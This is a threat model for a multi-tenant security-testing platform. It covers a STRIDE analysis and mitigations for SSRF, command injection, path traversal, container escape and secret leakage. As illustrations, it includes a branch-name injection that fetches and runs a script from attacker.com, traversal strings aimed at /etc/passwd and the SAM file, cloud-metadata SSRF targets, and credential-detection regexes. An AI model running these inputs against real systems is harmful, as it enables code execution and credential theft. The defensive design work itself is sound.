# Comprehensive Threat Model and Security Architecture

## 1. System Overview and Trust Boundaries

The **End-to-End Application Assurance and Security Testing Platform** operates in a multi-tenant, distributed environment where users initiate active security scans, functional tests, and performance loads against target applications and codebases.

Because security testing platforms naturally execute code analysis, invoke external binaries, and dispatch network probes, they present a high-value attack target. An insecure scanner can be leveraged as an open proxy, a server-side request forgery (SSRF) conduit into internal clouds, or a vector for remote code execution (RCE).

### 1.1 Architectural Trust Boundaries

```
[ UNTRUSTED ZONE: Public Internet / Client Browsers ]
       │
       │ HTTPS / JWT Authentication
       ▼
[ BOUNDARY 1: API Gateway & Backend Application ]
   - apps/backend (Node.js / Express)
   - Input validation (Zod)
   - Authentication & RBAC Guards
       │
       ├─────────────────────────────────┐
       │ Internal TCP (Authenticated)    │ Internal TCP (Authenticated)
       ▼                                 ▼
[ BOUNDARY 2: Data Persistence ]  [ BOUNDARY 3: Queue & Coordination ]
   - MongoDB 7.x (Credentials)       - Redis 7.x (Password, TLS)
   - Durable finding storage         - BullMQ job distribution
       │                                 │
       │                                 │ Job Dispatch
       │                                 ▼
       │                          [ BOUNDARY 4: Test Worker Daemons ]
       │                             - workers/test-worker
       │                             - Secret Redaction Filter
       │                             - Docker Engine Client
       │                                 │
       │                                 │ Ephemeral Container Launch
       │                                 ▼
       │                          [ BOUNDARY 5: Ephemeral Tool Sandboxes ]
       │                             - Semgrep / Playwright / ZAP / k6
       │                             - Read-only root filesystem
       │                             - Drop all Linux capabilities
       │                             - No access to Docker socket
       │                                 │
       │                                 │ Filtered Egress
       ▼                                 ▼
[ OUTSIDE SYSTEM: Controlled Test Targets ]
   - Whitelisted Target Web Applications
   - Target Git Repositories
```

---

## 2. STRIDE Threat Analysis

| Category | Threat Description | Attacked Component | Impact | Architectural Mitigation |
| :--- | :--- | :--- | :--- | :--- |
| **Spoofing** | Attacker crafts forged JWT or session cookie to impersonate an Admin or another tenant. | Backend API Auth Middleware | Complete unauthorized platform access. | Cryptographic signing using strong asymmetric keys or high-entropy HS256 secrets; strict claims validation (`sub`, `orgId`, `exp`); revocation tracking via Redis. |
| **Spoofing** | Compromised worker or rogue node injects fraudulent findings into the database. | Worker Queue / Backend | Corrupted vulnerability records; false compliance reports. | Workers authenticate to Redis with dedicated credentials; findings are ingested via worker-specific authenticated internal APIs or secured message channels. |
| **Tampering** | User or attacker tampers with finding severity or status to bypass CI/CD quality gates. | Backend Findings API | Unsafe code deployed to production. | Server-side RBAC: only `Admin` or authorized `Auditor` roles can suppress findings; every status modification requires an audit rationale and is permanently logged. |
| **Tampering** | Attacker tampers with scan configuration parameters to alter tool execution logic. | Project Config / Scanner Harness | Executing unapproved commands or scripts. | Strict Zod validation schemas reject unexpected keys; CLI arguments are strictly mapped from an allowed enum list rather than passed raw. |
| **Repudiation** | User triggers unauthorized intrusive scan against an unapproved target and denies responsibility. | Scan Orchestration / Audit Log | Legal liability; compliance violation. | Immutable audit log records every scan trigger with `userId`, `timestamp`, `ipAddress`, `targetUrl`, and `commitSha`. Targets must be pre-approved in the project whitelist. |
| **Information Disclosure** | Target application secrets, API tokens, or PII exposed in raw scan outputs or stack traces. | Raw Artifact Storage / Findings DB | Credential compromise. | Multi-pass regex and entropy-based Secret Redaction Engine filters raw stdout/stderr and HTTP payloads before storing findings or artifacts in MongoDB. |
| **Information Disclosure** | Tenant A queries or receives findings belonging to Tenant B (multi-tenancy leakage). | Findings & Run Query APIs | Data confidentiality breach. | Mandatory multi-tenant tenancy filter injected at the data access layer: all database queries enforce `{ organizationId: req.user.orgId }`. |
| **Denial of Service** | Malicious user submits hundreds of concurrent scans to exhaust worker queues and host memory. | BullMQ / Worker Host | Platform unavailability; queue starvation. | Concurrency limits per organization and project; global rate limiting; queue depth caps; hard CPU/memory limits per container. |
| **Denial of Service** | Target application causes scanner to hang indefinitely (tarpit, infinite loop, slowloris). | Tool Runner Sandbox | Worker threads permanently blocked. | Enforced execution timeouts at the worker layer (`timeoutMs`), container termination via `SIGKILL` on timeout breach, and per-tool timeout limits. |
| **Elevation of Privilege** | Container breakout from scanner container into worker host OS. | Docker Tool Sandbox | Complete host compromise. | Containers run without root privileges (`--user 10001:10001`), root filesystem mounted read-only, `--cap-drop=ALL`, `no-new-privileges:true`, and strict isolation from the host Docker socket. |
| **Elevation of Privilege** | User escalates from `Viewer` to `Admin` by mutating their own role in user update payload. | User Management API | Full tenant takeover. | Server-side role assignment authorization: only an existing `Admin` can alter roles; role updates are strictly validated and forbidden on self-service profile updates. |

---

## 3. High-Priority Threat Scenarios and Concrete Mitigations

### 3.1 Server-Side Request Forgery (SSRF) Defense

#### The Threat
Attackers configure scan targets pointing to internal private IP addresses (e.g. `http://192.168.1.50:8080`, `http://localhost:27017`) or cloud metadata endpoints (`http://169.254.169.254/latest/meta-data/`) using tools like OWASP ZAP, Playwright, or k6, attempting to steal IAM instance credentials or scan internal network topology.

#### Concrete Mitigation Architecture

The assurance platform implements a two-tier defense-in-depth architecture against SSRF:

##### Tier 1: Ingestion & Enqueue Validation (`packages/shared/src/schemas/project.schema.ts`)
1. **WHATWG Normalization**: URLs are parsed strictly via WHATWG `new URL()`.
2. **Protocol Lockdown**: Only explicit `http:` and `https:` schemes are permitted. Schemes such as `file:`, `gopher:`, `ftp:`, `data:`, or `javascript:` are rejected.
3. **Credential Stripping**: Targets with embedded credentials (`user:pass@host`) are strictly rejected.
4. **Port Enforcement**: Target ports must strictly match project whitelisted ports. If the whitelist specifies no port, standard ports 80/443 are required; non-standard ports (e.g., `:22`, `:8080`, `:27017`, `:6379`) are rejected unless explicitly whitelisted.
5. **Subdomain Confusion Prevention**: Suffix matching requires dot-boundary delimiter (`.domain.com`), preventing malicious subdomains like `evilattacker.com` matching `attacker.com`.
6. **IP Literal Restriction**: Raw IP addresses in target URLs are forbidden unless explicitly whitelisted by an administrator.

##### Tier 2: Execution-Time Network Protections (Worker & Container Sandbox)
1. **Pre-Flight DNS Resolution & IP Filtering**:
   - Before dispatching any scan, the backend and worker resolve the hostname to all associated IP addresses using `dns.promises.lookup` with `{ all: true }`.
   - The resolved IPs are verified against blacklisted ranges:
     - Loopback: `127.0.0.0/8`, `::1/128`
     - Private Networks: `10.0.0.0/8`, `172.16.0.0/12`, `192.168.0.0/16`
     - Link-Local & Cloud Metadata: `169.254.0.0/16`, `169.254.169.254`, `fe80::/10`
     - Carrier-Grade NAT: `100.64.0.0/10`
     - Multicast / Reserved / Broadcast: `224.0.0.0/4`, `240.0.0.0/4`, `0.0.0.0/8`, `255.255.255.255/32`
     - IPv6 Mapped IPv4 literals: `::ffff:127.0.0.1`, `::ffff:169.254.169.254`
   - If an IP falls in a forbidden range, the job immediately terminates with an `SSRF_TARGET_REJECTED` error.
2. **DNS Rebinding Prevention (TOCTOU Defense)**:
   - The resolved safe IP address is pinned or passed directly to the scanner where supported (or pinned via `/etc/hosts` in ephemeral containers).
3. **HTTP Redirect Interception**:
   - Dynamic scanners and HTTP clients must hook redirect chains, validating each redirect location through the Tier 1 whitelist and Tier 2 DNS/CIDR filter before following. If a redirect targets an internal IP or unauthorized domain, the request is aborted immediately.
4. **Network-Level Sandboxing**:
   - Ephemeral worker containers run inside a dedicated Docker bridge network (`assurance-sandbox-net`) with egress firewall rules preventing traffic to the Docker host or cloud metadata IP (`169.254.169.254`).

---

### 3.2 Command Injection and Arbitrary Code Execution Prevention

#### The Threat
When invoking tools such as Semgrep, Trivy, or k6, user-supplied project options or branch names could contain shell metacharacters (e.g., `git checkout "main; curl attacker.com/script | sh"`), leading to command injection and remote code execution on the worker host.

#### Concrete Mitigation Architecture
1. **Zero Shell Execution**:
   - Use of `child_process.exec()` is strictly forbidden in the codebase and enforced by ESLint rule `no-restricted-properties`.
   - All external processes must use `child_process.execFile()` with distinct, parameterized argument arrays.
2. **Strict Parameter Validation**:
   - All arguments (commit SHAs, branch names, rule sets) are validated against strict regex patterns (e.g., commit SHA: `/^[0-9a-f]{40}$/i`).
3. **Containerized Tool Runners**:
   - Rather than executing CLI tools directly on the host worker, dynamic scanners run inside disposable Docker containers where arguments are passed as fixed JSON or isolated container entrypoints.

---

### 3.3 Path Traversal and Arbitrary File Access

#### The Threat
Attackers configure repository paths, artifact export paths, or report names containing directory traversal sequences (e.g., `../../../../etc/passwd` or `..\..\Windows\System32\config\SAM`) to read or overwrite system files on the worker host.

#### Concrete Mitigation Architecture
1. **Path Canonicalization & Confinement**:
   - All filesystem operations resolve target paths using `path.resolve()` and verify that the resulting canonical path starts with the designated sandbox root directory:
   ```typescript
   export function assertPathContained(targetPath: string, rootDir: string): string {
     const resolvedTarget = path.resolve(rootDir, targetPath);
     const resolvedRoot = path.resolve(rootDir);
     if (!resolvedTarget.startsWith(resolvedRoot + path.sep) && resolvedTarget !== resolvedRoot) {
       throw new PathTraversalError(`Attempted path traversal outside boundary: ${targetPath}`);
     }
     return resolvedTarget;
   }
   ```
2. **Ephemeral Scoped Directories**:
   - Each scan job operates in an isolated temporary directory (e.g., `/tmp/scans/${runId}/`) which is securely purged upon job completion or termination.

---

### 3.4 Worker and Container Isolation

#### The Threat
A vulnerability inside a scanner engine (e.g., an unpatched memory corruption bug in an AFL/libFuzzer dependency or an exploit in a headless Chromium binary used by Playwright) could allow an attacker to escape the sandbox and compromise the host.

#### Concrete Mitigation Architecture
1. **Unprivileged Container Execution**:
   - Ephemeral containers run with an unprivileged non-root user (`--user 10001:10001`).
   - All Linux capabilities are dropped: `--cap-drop=ALL`.
   - Prevent gaining additional privileges: `--security-opt=no-new-privileges:true`.
2. **Filesystem Hardening**:
   - Root filesystem is mounted read-only: `--read-only`.
   - Writable directories are limited to an isolated, non-executable tmpfs mount: `--tmpfs /tmp:rw,noexec,nosuid,size=512m`.
3. **Docker Socket Protection**:
   - The Docker socket (`/var/run/docker.sock`) is NEVER mounted into worker tool containers.
   - Worker daemons interact with the Docker daemon exclusively via a restricted client wrapper, preventing nested container escape.

---

### 3.5 Sensitive Data Protection and Redaction Engine

#### The Threat
Raw scanner outputs, HTTP request/response dumps from ZAP, or Playwright network logs contain sensitive tokens, API keys, passwords, or Authorization headers that are subsequently exposed in findings or test run logs.

#### Concrete Mitigation Architecture
1. **Multi-Pass Redaction Filter**:
   - Before persisting any finding, raw artifact, or log stream to MongoDB or disk, the payload passes through the `SecretRedactor` pipeline.
   - Masks sensitive HTTP headers (`Authorization`, `Cookie`, `X-Api-Key`, `Set-Cookie`).
   - Detects and replaces patterns matching:
     - JWT tokens (`ey[A-Za-z0-9_-]+\.[A-Za-z0-9_-]+\.[A-Za-z0-9_-]+`) $\to$ `[REDACTED_JWT]`
     - Private keys (`-----BEGIN PRIVATE KEY-----`) $\to$ `[REDACTED_PRIVATE_KEY]`
     - AWS / Cloud credentials (`AKIA[0-9A-Z]{16}`) $\to$ `[REDACTED_AWS_KEY]`
     - Common password parameters in query strings or JSON bodies (`"password": "..."`) $\to$ `"password": "[REDACTED]"`

---

### 3.6 Resource Bounding and Denial-of-Service Protection

#### The Threat
Runaway scans, infinite loops in targets, or memory leaks exhaust CPU, memory, and disk on the worker system, causing cascading failures.

#### Concrete Mitigation Architecture
1. **Execution Timeouts**:
   - Strict default timeouts per tool (e.g., SAST: 5m, DAST: 15m, E2E: 10m, k6: 10m).
   - AbortController signals trigger process kill if the timeout expires.
2. **Container Resource Caps**:
   - Memory limits: `--memory=2g --memory-swap=2g`.
   - CPU quota: `--cpus=2.0`.
   - PIDs limit: `--pids-limit=100` (prevents fork bombs).
3. **Queue Bounding**:
   - BullMQ concurrency limited to 2 active jobs per worker process.
   - Rate limiters on scan trigger endpoints (`max: 10 scans/minute per organization`).

---

## 4. Security Verification Checklist and Quality Gates

Before any phase is marked production-ready, it must pass the following verification checklist:

- [ ] **Static Code Security**: Semgrep and ESLint security plugins run on all commits with zero critical/high findings.
- [ ] **Dependency Audit**: `npm audit` and Trivy show zero high or critical CVEs in production dependencies.
- [ ] **Authentication Robustness**: Passwords hashed with Argon2id; JWT tokens signed with minimum 256-bit secret; refresh tokens hashed and revocable in Redis.
- [ ] **RBAC Verification**: Unit tests verify that every privileged endpoint rejects unprivileged roles with HTTP 403.
- [ ] **Input Sanitization**: All endpoint inputs validated against strict Zod schemas; non-whitelisted properties stripped.
- [ ] **SSRF Unit & Integration Tests**: Automated tests verify rejection of loopback, private IP, and metadata addresses.
- [ ] **Secret Redaction Tests**: Automated tests feed simulated credentials into the redaction filter and verify 100% redaction in persisted output.
- [ ] **Sandbox Hardening**: Container execution tests verify that scanner processes cannot write to root filesystem or access host network.
